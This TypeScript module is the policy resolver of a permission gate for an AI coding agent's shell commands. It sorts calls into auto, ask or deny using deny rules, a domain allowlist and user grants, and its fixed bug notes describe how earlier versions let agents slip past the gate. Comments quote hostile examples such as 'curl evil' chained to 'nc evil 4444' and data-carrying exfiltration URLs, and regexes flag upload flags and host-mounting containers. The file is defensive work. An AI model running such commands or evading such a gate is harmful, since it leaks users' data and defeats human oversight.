/**
 * Outcome resolution. Precedence is fixed: deny > ledger > class default.
 *
 * A class set to `auto` can never lift the secrets deny tier or a network domain
 * that is not on the allowlist.
 *
 * @module dsh-vibe-guard/policy
 */

import { SECRETS_HINT } from './strings.ts'
import { normalizeHost, splitCommand, words, type EffectClass } from './classifier/index.ts'
import type { Provenance, TrustLedger } from './ledger.ts'
import { capabilityFor, type Capability, type CapabilityRegistry } from './capabilities.ts'
import { NetworkGate, suggestedAlternative } from './network.ts'
import type { Rule, RuleStore } from './rules.ts'

/** A command that walks directories: a deny rule on a child also covers a parent operand (`grep -r x ~`, `rm -rf ~`). */
const RECURSIVE = /(^|\s)(-[A-Za-z]*[rR]\b|--recursive\b|-[A-Za-z]*[rR][A-Za-z]*\s)|\b(find|du|tar|rsync|zip|rg|ag|tree)\b/

export type Mode = 'auto' | 'ask' | 'deny'

/** The agent-facing line on every blocked call: escalate, do not work around it. */
export const ESCALATE_HINT = 'Blocked. Do not retry another way — escalate to the user (approval prompt, or ask for the access you need).'

/** Per-class tri-state override, user-configurable. */
export type ClassTable = Record<EffectClass, Mode>

/** The original posture: ask at every boundary, and never auto-allow what the parser cannot read. */
export const STRICT_TABLE: ClassTable = {
  'read-only': 'auto', 'workspace-write': 'auto', exec: 'ask', 'outside-workspace': 'ask',
  network: 'ask', destructive: 'ask', secrets: 'ask', 'rule-write': 'ask',
}

/** Vibe Guard off: the host's own sandbox/approval rules decide. Rule-write and the
 *  opaque-command floor keep their guard — the promise "never auto-allow what cannot
 *  be parsed" holds at every tier. Secrets are reviewable, not hard-blocked. */
export const OFF_TABLE: ClassTable = {
  'read-only': 'auto', 'workspace-write': 'auto', exec: 'ask', 'outside-workspace': 'auto',
  network: 'auto', destructive: 'auto', secrets: 'ask', 'rule-write': 'ask',
}

/** Default "steer" posture: work flows; only destructive and non-fetch network calls are stopped, and the model is asked to reflect first. */
export const DEFAULT_TABLE: ClassTable = {
  'read-only': 'auto',
  'workspace-write': 'auto',
  exec: 'auto',
  'outside-workspace': 'auto',
  network: 'auto',
  destructive: 'ask',
  secrets: 'ask',
  // The rule tool can never be auto-allowed: a rule is written only by a
  // confirmed call. Policy.resolve refuses to auto-allow this class even if the
  // table is set to auto, so the requirement is enforced by the gate.
  'rule-write': 'ask',
}

export interface Resolution {
  mode: Mode
  reason: string
  /**
   * The agent-facing wording when it differs from `reason` (R2): `reason` is
   * written for the ask tier and the audit log ("ask: ... requires a
   * decision", "the LLM reviewer decides"), which in the auto tier would tell
   * the agent a user decision is pending or that a review happened when
   * neither is true. The policy now carries BOTH wordings instead of the gate
   * regex-rewriting strings across the module boundary. Undefined = the agent
   * faces `reason` unchanged.
   */
  agentReason?: string
  provenance: Provenance
  /** Presentation text for the UI, distinct from the logged reason. */
  displayReason: Record<string, string>
  /** What the agent must do next when the call is not allowed. */
  hint?: string
}

export interface PolicyInput {
  cls: EffectClass
  fingerprint: string
  scope: string
  host: string | null
  /** Every host the call contacts (BUG-57): the allowlist check runs over ALL
   *  of them — a compound command must not hide an unlisted host behind an
   *  allowed one. Falls back to `host` when not supplied. */
  hosts?: string[]
  tool: string
  command: string
  /** The capability THIS call needs, so a grant is checked against what was granted. */
  capability?: Capability
  /** Resolved target path, for a path-prefix rule. */
  path?: string | null
  /** R7: EVERY resolved path of the call — a deny rule matches on any of them. */
  paths?: string[]
  /** The action a rule is keyed on: class name or normalized command AST. */
  ruleAction?: string
  /** Normalized command part of this call, matched against a rule action. */
  commandPart?: string
  /** True when the command could not be parsed (variables, substitution, a `-c` payload). */
  opaque?: boolean
  /** True when every resolved path stays inside the workspace root. */
  insideWorkspace?: boolean
  /** The user's latest message asked for web research (user-sourced text only). */
  webResearch?: boolean
  /** The project key (workspace root) for `scope: 'project'` rules. */
  project?: string
}

/**
 * A read-only fetch: curl/wget, no upload, non-GET verb, or file-writing output
 * flag, output piped only into read-only filters.
 *
 * BUG-56: the check runs per `splitCommand` part. The old version split on `|`
 * only, so `curl evil\nnc evil 4444` (or a lone `&`) read as one "fetch" and
 * auto-passed — while the classifier itself had split the command into two.
 * Every part must now be a plain fetch or a read-only filter.
 */
export function isFetchOnly(command: string): boolean {
  const { parts, opaque } = splitCommand(command)
  if (opaque || parts.length === 0) return false
  const [first, ...rest] = parts
  if (!isFetchSegment(first)) return false
  return rest.every((seg) => FILTER_SEGMENT.test(seg))
}

/**
 * Does a URL in the command carry data (query, fragment, userinfo) or an unusually
 * long path? A GET to an unlisted host can still EXFILTRATE: `curl https://x/?d=<file>`.
 * The silent fetch auto-pass is for plain page fetches; anything carrying data waits
 * for the reviewer (a user-requested web-research turn is exempt, see resolve()).
 */
export function urlCarriesData(command: string): boolean {
  for (const m of command.matchAll(/\b[a-z][a-z0-9+.-]*:\/\/[^\s'"`]+/gi)) {
    const url = m[0]
    if (/[?#]/.test(url) || /\/\/[^/]*@/.test(url) || url.length > 200) return true
  }
  return false
}

/** One pipe segment: a bare curl/wget with no chaining, substitution, redirect,
 *  body/upload flag, or file-output flag (including combined short clusters). */
function isFetchSegment(segment: string): boolean {
  if (!/^\s*(curl|wget)\b/.test(segment)) return false
  // Chaining, substitution, redirects: splitCommand's separators are exactly
  // what a "fetch" must not hide, so any of them disqualifies the segment.
  if (/[;&\n`$()<>]/.test(segment)) return false
  for (const a of words(segment).slice(1)) {
    if (!a.startsWith('-')) continue
    if (a.startsWith('--')) {
      const name = /^--([a-z0-9-]+)/i.exec(a)?.[1] ?? ''
      if (/^(data|data-raw|data-binary|data-urlencode|data-ascii|form|form-string|upload|upload-file|post|put|output|request|request-target|head|json|config|user|proxy-user|post-file|post-data|body-file|body-data|method|input-file|directory-prefix)$/.test(name)) return false
      continue
    }
    // Pure short cluster: -o/-O write a file, and combined forms (-qO, -Oq)
    // carry them — the old word-boundary check missed those.
    // R1: also attached values (`-d@f`, `-ofile`) and body/auth/config flags anywhere in a cluster.
    if (/^-[A-Za-z]*[doOFTKuiP]/.test(a)) return false // -d data, -F form, -T upload-file, -K config, -u auth, -i input list
  }
  // -X POST|PUT|PATCH|DELETE (with or without a separator: -XPOST).
  if (/(^|\s)-X\s*(POST|PUT|PATCH|DELETE)/i.test(segment)) return false
  return true
}

/** Pipe tails that only read: head/tail/grep/jq/wc/sort/uniq/cut, no chaining. */
const FILTER_SEGMENT = /^\s*(head|tail|grep|jq|wc|sort|uniq|cut)\b[^;&`$\n()<>]*$/

/**
 * R3: network calls that are not "fetch a page": force/delete pushes, repo deletion, package
 * installs and publishes (arbitrary install scripts), containers with a host mount or
 * privileges, cloud deletes, `rsync --delete`. Plain `git push/pull/fetch`, `curl` GETs, `docker ps/build`
 * and local runners (`npm test`) are NOT risky. A risky call never rides an allowlisted domain,
 * the fetch auto-pass or a capability grant; only the user's exact-command grant or allow rule lifts it.
 */
export function isRiskyNetwork(command: string): boolean {
  const { parts } = splitCommand(command)
  return parts.some((part) => {
    const argv = words(part)
    const cmd = argv[0] === 'command' || argv[0] === 'nice' || argv[0] === 'nohup' || argv[0] === 'sudo' ? argv[1] ?? '' : argv[0] ?? ''
    const rest = argv.slice(argv.indexOf(cmd) + 1)
    const sub = rest.find((a) => !a.startsWith('-')) ?? ''
    const flags = rest.filter((a) => a.startsWith('-'))
    switch (cmd) {
      case 'git': {
        if (sub !== 'push') return false
        const args = rest.slice(rest.indexOf('push') + 1)
        return args.some((a) => /^--(force|force-with-lease|force-if-includes|delete|mirror|prune)\b/.test(a) || /^-[A-Za-z]*[fd]/.test(a) && !a.startsWith('--') || /^[:+]./.test(a))
      }
      case 'gh': return argv.some((a) => /^delete$/i.test(a) || /^(archive|transfer)$/.test(a)) || (sub === 'api' && /(^|\s)(-X|--method)[\s=]*(?!GET\b)[A-Za-z]/i.test(part))
      case 'npm': case 'pnpm': case 'yarn': case 'npx': case 'bunx': case 'uvx': case 'pipx': case 'pip': case 'pip3': case 'uv': case 'poetry': case 'cargo': case 'go':
        return ['npx', 'bunx', 'uvx', 'pipx'].includes(cmd) || ['install', 'i', 'ci', 'add', 'remove', 'uninstall', 'update', 'upgrade', 'publish', 'get'].includes(sub)
      case 'apt': case 'apt-get': case 'dnf': case 'pacman': case 'brew': return sub !== '' && !['search', 'show', 'info', 'list', 'policy', 'depends', 'rdepends', 'outdated'].includes(sub)
      case 'docker': case 'podman': {
        if (!['run', 'create', 'exec', 'compose'].includes(sub)) return false
        if (flags.some((a) => /^--(privileged|pid=host|net=host|network=host|userns=host|cap-add|device|security-opt)/.test(a))) return true
        for (let i = 0; i < rest.length; i++) {
          const a = rest[i]
          const v = a === '-v' || a === '--volume' || a === '--mount' ? rest[i + 1] ?? '' : /^(-v|--volume=|--mount=)/.test(a) ? a.replace(/^(-v|--volume=|--mount=)/, '') : null
          if (v === null) continue
          const src = (/source=([^,]+)|src=([^,]+)/.exec(v)?.slice(1).find(Boolean)) ?? v.split(':')[0]
          if (/^(\/|~|\$HOME)/.test(src) && /^(\/|~|\$HOME)(?:$|etc|root|home|var|usr|boot|proc|sys|dev|mnt|opt|srv|lib|bin|sbin|run|\/)/.test(src) && !/^\/home\/[^/]+\/(work|projects?|src)\b/.test(src)) return true
          if (/docker\.sock|podman\.sock/.test(src)) return true
        }
        return false
      }
      case 'rsync': return flags.some((a) => /^--(delete|remove-source-files)/.test(a))
      case 'aws': case 'gcloud': return argv.some((a) => /^(rm|rb|delete|terminate|destroy|remove)([-_]|$)/.test(a))
      default: return false
    }
  })
}

export class Policy {
  table: ClassTable
  /** Strict posture = the table asks on exec and network. */
  get strict(): boolean { return this.table.exec === 'ask' && this.table.network === 'ask' }
  private ledger: TrustLedger
  private network: NetworkGate
  private capabilities: CapabilityRegistry
  private rules: RuleStore | null

  constructor(
    ledger: TrustLedger,
    network: NetworkGate,
    capabilities: CapabilityRegistry,
    table: ClassTable = DEFAULT_TABLE,
    rules: RuleStore | null = null,
  ) {
    this.table = { ...table }
    this.ledger = ledger
    this.network = network
    this.capabilities = capabilities
    this.rules = rules
  }

  /**
   * Resolve one call. Precedence is fixed: deny tier > user deny rules > network >
   * ledger > user allow rule > capability > class default. A user deny rule is
   * permanent — nothing, including a later allow rule or a tier change, lifts it.
   */
  resolve(input: PolicyInput): Resolution {
    // 2. User deny rules, permanent once written. A host deny rule matches when
    // ANY host of a compound command is its target (BUG-57).
    if (this.rules !== null) {
      const deny = this.rules.denyMatch(input.scope, input.paths ?? input.path ?? null, input.hosts ?? input.host, input.project, RECURSIVE.test(input.command))
      if (deny !== undefined) {
        const reason = `deny tier: user rule "${deny.text}" (confirmed ${new Date(deny.at).toISOString()}) covers this call. A deny rule cannot be overridden by an allow rule, a grant, or a tier change.`
        return {
          mode: 'deny', reason, provenance: 'user-instruction', displayReason: { en: reason },
          hint: 'Blocked for good. Do not retry another way — ask the user to revoke the rule if this should run.',
        }
      }
    }

    // 1. Secrets are NOT a hard block (BUG-54): a call that touches a secrets path
    //    becomes an ask and is routed to the LLM reviewer, which judges whether this
    //    exact read serves the user's task. A user deny rule (step 2) still wins.
    if (input.cls === 'secrets') {
      const reason = `ask: ${input.command} touches a secrets path. The LLM reviewer decides whether this read serves the user's task.`
      return {
        mode: 'ask', reason, provenance: 'class-default', displayReason: { en: reason },
        // R2: at the auto tier no review happened from the agent's seat — say so.
        agentReason: `${input.command} touches a secrets path. No reviewer cleared it.`,
        hint: SECRETS_HINT,
      }
    }

    // 2. Network default-deny. An unlisted domain is not a grant, even if the
    //    class is set to auto. A listed domain resolves to auto — the allowlist
    //    entry is itself user-sourced evidence.
    const risky = input.cls === 'network' && isRiskyNetwork(input.command)
    if (input.cls === 'network' && !risky) {
      // BUG-57: EVERY host of a compound command is checked. The old version
      // keyed on `host` (the first one) only, so `ssh allowed && curl evil`
      // auto-passed behind the allowed host. A network call with no host at
      // all (`npm install`, registry-only) falls through to the class default
      // exactly as before — the allowlist has nothing to key on.
      const hosts = input.hosts ?? (input.host !== null ? [input.host] : [])
      const unlisted = hosts.filter((h) => !this.network.allowed(input.scope, h))
      if (hosts.length === 0) {
        // fall through: no host to check
      } else if (unlisted.length === 0) {
        const grant = this.network.view(input.scope).find((g) => g.domain === normalizeHost(hosts[0]))
        const reason = `auto: domain ${hosts[0]} is on the session allowlist (granted ${new Date(grant?.grantedAt ?? 0).toISOString()} by ${grant?.source ?? 'user'}).`
        return { mode: 'auto', reason, provenance: grant?.source === 'user' ? 'user-instruction' : 'approval-click', displayReason: { en: reason } }
      } else if (input.webResearch === true && isFetchOnly(input.command) && !/\bgit\s+push\b/.test(input.command)) {
        // "pls research on the web" in the user's own latest message makes plain fetches
        // fine for THIS turn only. Not an allowlist entry; uploads, ssh, push, installs still ask.
        const reason = `auto: you asked for web research in your latest message, so a read-only fetch of ${hosts[0]} is allowed for this turn.`
        return { mode: 'auto', reason, provenance: 'user-instruction', displayReason: { en: reason } }
      } else if (!this.strict && unlisted.length === hosts.length
        && isFetchOnly(input.command) && !urlCarriesData(input.command) && !/\bgit\s+push\b/.test(input.command)) {
        // Only a plain read-only FETCH (curl/wget GET, no file output) rides the
        // "read-only fetch" auto-pass in the steer posture, and only when EVERY
        // host of the call is an unlisted fetch target — a command that mixes an
        // allowlisted host with an unlisted one is not "a fetch of an allowed
        // domain" (BUG-57). Everything else network — ssh, scp, nc, git clone,
        // uploads, push — must be on the allowlist: the old `!curl-wget → auto`
        // branch waved ssh to any host through as a "read-only fetch".
        const reason = `auto: read-only fetch of ${hosts[0]}.`
        return { mode: 'auto', reason, provenance: 'class-default', displayReason: { en: reason } }
      } else {
        const alt = suggestedAlternative(input.command)
        const names = unlisted.join(', ')
        const reason = `network: ${names} ${unlisted.length === 1 ? 'is' : 'are'} not on this session's domain allowlist (default-deny). Sanctioned alternative: ${alt}`
        return { mode: 'ask', reason, provenance: 'class-default', displayReason: { en: reason }, hint: ESCALATE_HINT }
      }
    }

    // 3. Ledger: only user-sourced evidence can downgrade ask to auto.
    const grant = this.ledger.lookup(input.fingerprint, input.scope)
    if (grant !== undefined) {
      const reason = `auto: user-sourced grant for the exact parsed command (scope ${input.scope}, expires ${new Date(grant.expiresAt ?? 0).toISOString()}).`
      return { mode: 'auto', reason, provenance: grant.source === 'user' ? 'user-instruction' : 'approval-click', displayReason: { en: reason } }
    }

    // 4. User allow rule — authority is the confirmed call, keyed on the action,
    // never a glob. A deny rule has already been checked above and always wins.
    if (this.rules !== null && input.opaque !== true) { // R6: an allow rule never lifts a command the parser cannot read
      const allow = this.rules.allowMatch(input.scope, input.ruleAction ?? input.fingerprint, input.commandPart ?? '', input.project)
      if (allow !== undefined) {
        const reason = `auto: user rule "${allow.text}" (confirmed ${new Date(allow.at).toISOString()}, scope ${allow.scope}) allows this action.`
        return { mode: 'auto', reason, provenance: 'user-instruction', displayReason: { en: reason } }
      }
    }

    // 5. Capability grant, checked against the capability THIS call needs — a
    // tool-wide `read` grant must not auto-allow a destructive call.
    const needed = input.capability ?? capabilityFor(input.cls, input.host ?? null)
    const capGrant = risky ? undefined : this.capabilities.granted(input.tool, needed, input.scope)
    if (capGrant !== undefined) {
      const reason = `auto: capability grant ${capGrant.capability.kind} for tool "${input.tool}" (granted ${new Date(capGrant.grantedAt).toISOString()}).`
      return { mode: 'auto', reason, provenance: capGrant.source === 'user' ? 'user-instruction' : 'approval-click', displayReason: { en: reason } }
    }

    // 6. An unparseable command can never reach the class default as auto — at
    //    ANY tier, including the strict table where most classes are auto. The
    //    promise is "never auto-allow what cannot be parsed": a variable, a command
    //    substitution or a `-c` payload hides the effect, so the class the parser
    //    picked (often read-only for `echo $HOME`) is not evidence of safety. User-
    //    sourced authority above still covers it — the user approved that exact
    //    string — but the class default alone cannot.
    // The rule tool carries no `command` string, so classify() marks every
    // rule-write call opaque — but there is nothing to parse: the rule's own
    // action/target/effect arguments are the payload. The opaque floor must
    // not fire for it, or the ask reason reads "the command cannot be parsed
    // ()" instead of the rule-write explanation (Pass 2, 2026-12-26).
    if (input.opaque === true && input.cls !== 'rule-write') {
      const reason = `ask: the command cannot be parsed (${input.command}), so its effect is unknown. The class default cannot auto-allow what the parser cannot read.`
      return {
        mode: 'ask', reason, provenance: 'class-default', displayReason: { en: reason },
        agentReason: `the command cannot be parsed (${input.command}), so its effect is unknown. The class default cannot auto-allow what the parser cannot read.`,
        hint: ESCALATE_HINT,
      }
    }

    // 7. Destructive is scoped by where it lands. Deleting inside the workspace is
    //    ordinary work the sandbox already covers, so `rm build/` runs. The same
    //    command aimed at the home root, `/`, or anything outside the workspace is
    //    escalation territory, not a silent block.
    if (input.cls === 'destructive' && input.insideWorkspace === true) {
      const reason = 'auto: destructive inside the workspace, which the sandbox already covers.'
      return { mode: 'auto', reason, provenance: 'class-default', displayReason: { en: reason } }
    }

    // 8. Class default. `rule-write` can never be auto-allowed, whatever the table
    //    says: the agent may propose a rule, only a confirmed call writes one.
    if (input.cls === 'rule-write') {
      const reason = 'rule-write: a rule is written only by a confirmed call. This class cannot be set to auto.'
      return { mode: 'ask', reason, provenance: 'class-default', displayReason: { en: reason }, hint: ESCALATE_HINT }
    }

    const mode = risky ? 'ask' : this.table[input.cls] ?? 'ask'
    if (risky) {
      const reason = `ask: ${input.command} is a risky network operation (force/delete push, repo delete, install/publish, host-mounting container, cloud delete). The LLM reviewer decides.`
      return { mode: 'ask', reason, provenance: 'class-default', displayReason: { en: reason }, agentReason: 'risky network operation: it is not auto-allowed.', hint: ESCALATE_HINT }
    }
    // A class the user set to deny is not a wall: it becomes an escalation, so the
    // user can still approve this one call. Only the secrets tier and a user deny
    // rule block outright, and both say so in their hint.
    if (mode === 'deny') {
      const reason = `ask: class "${input.cls}" is set to deny, so this needs the user's decision.`
      return {
        mode: 'ask', reason, provenance: 'class-default', displayReason: { en: reason },
        agentReason: `class "${input.cls}" is set to deny, so it is not auto-allowed.`,
        hint: ESCALATE_HINT,
      }
    }
    // `exec` means "the parser cannot tell what this does". A command that reaches
    // the class default as `exec` has already been shown to stay inside the workspace
    // and touch no network, no secrets and nothing destructive — a stricter class
    // would have won. The sandbox already covers exactly that, so the plugin must not
    // be stricter than the sandbox: `npm test` runs without a prompt. An unparseable
    // command (variables, substitution, a `bash -c "..."` payload) stays ask, because
    // the payload is invisible here. A user-set exec mode always wins over this.
    if (input.cls === 'exec' && mode === 'ask' && input.opaque !== true) {
      const reason = 'auto: parsed command, no boundary crossed — the sandbox already covers it.'
      return { mode: 'auto', reason, provenance: 'class-default', displayReason: { en: reason } }
    }
    const reason = mode === 'auto'
      ? `auto: class "${input.cls}" is auto-allowed by the mode table.`
      : `ask: class "${input.cls}" requires a decision.`
    return {
      mode, reason, provenance: 'class-default', displayReason: { en: reason },
      agentReason: mode === 'ask' ? `class "${input.cls}" is not auto-allowed.` : undefined,
      hint: ESCALATE_HINT,
    }
  }
}
